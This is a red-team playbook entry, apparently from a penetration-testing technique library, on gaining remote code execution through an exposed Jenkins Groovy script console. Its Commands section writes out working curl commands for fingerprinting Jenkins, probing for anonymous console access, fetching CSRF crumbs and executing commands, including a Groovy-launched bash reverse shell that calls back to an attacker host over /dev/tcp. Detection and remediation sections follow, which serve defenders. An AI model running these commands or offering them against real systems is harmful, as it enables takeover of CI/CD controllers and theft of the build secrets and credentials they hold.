---
id: IA-JENKINS-SCRIPT-CONSOLE
title: "Jenkins Groovy Script Console Remote Code Execution"
category: initial-access
attack: ["T1190", "T1059"]
platforms: ["web", "linux", "network"]
tags: ["jenkins", "groovy", "ci-cd", "rce"]
tools: ["curl", "jenkins-cli", "nmap"]
risk: high
---
# Jenkins Groovy Script Console Remote Code Execution

> **ATT&CK:** T1190, T1059 · **Category:** Initial Access · **Platforms:** web, linux, network · **OPSEC risk:** high

## Overview

Jenkins exposes an administrative Groovy script console at /script (and the non-interactive /scriptText) that executes arbitrary Groovy on the controller JVM. When a Jenkins instance allows anonymous access, uses weak credentials, or has misconfigured matrix/authorization, an attacker reaches this console and gains code execution as the Jenkins service account, often with access to build secrets, credentials stores and connected agents. CI/CD controllers are high-value initial-access targets because of the secrets they hold.

## Commands

```bash
# Fingerprint Jenkins and its version from the X-Jenkins response header.
curl -sI "http://<TARGET>:8080/" | grep -i x-jenkins
# Check whether the script console is reachable anonymously (200) or requires auth (403/401).
curl -s "http://<TARGET>:8080/script" -o /dev/null -w "%{http_code}\n"
# Fetch a CSRF crumb when authentication/CSRF protection is enabled; include it as a header on POSTs.
curl -s -u <USER>:<TOKEN> "http://<TARGET>:8080/crumbIssuer/api/json"
# Confirm command execution with a benign proof (id/whoami) before anything further.
curl -s -u <USER>:<TOKEN> --data-urlencode 'script=println "id".execute().text' "http://<TARGET>:8080/scriptText"
# Groovy-launched reverse shell (start a listener first). Use only within authorized scope.
curl -s -u <USER>:<TOKEN> --data-urlencode 'script=def p=["/bin/bash","-c","bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"].execute();p.waitFor()' "http://<TARGET>:8080/scriptText"
# Alternative execution path via the Jenkins CLI groovy command (reads the script from stdin) when the HTTP console is filtered.
java -jar jenkins-cli.jar -s http://<TARGET>:8080/ -auth <USER>:<TOKEN> groovy =
```

## Detection & OPSEC

Every /script or /scriptText execution is written to the Jenkins controller log (jenkins.log) and the web access log with source IP and the submitted script when request logging is enabled; the Audit Trail plugin records script-console usage explicitly. Child processes forked from the Groovy VM (bash, curl, nc) are visible to host EDR as children of the Jenkins Java process, and the outbound reverse shell shows in egress/netflow. Anonymous 200s to /script are themselves an alertable misconfiguration. This is noisy and high-fidelity for defenders.

## Remediation

Enable security with a real authentication realm, disable anonymous read, and use matrix/project-based authorization so only named admins hold Overall/RunScripts. Keep CSRF protection on and keep Jenkins and plugins patched. Do not expose the controller to the internet; put it behind a VPN or SSO reverse proxy and segment it from production. Scope and rotate build credentials, run the controller as an unprivileged account, and alert on script-console use via the Audit Trail plugin and on the Java process spawning shells.

## References

- https://attack.mitre.org/techniques/T1190/
- https://book.hacktricks.xyz/network-services-pentesting/8080-pentesting-jenkins
- https://attack.mitre.org/techniques/T1059/

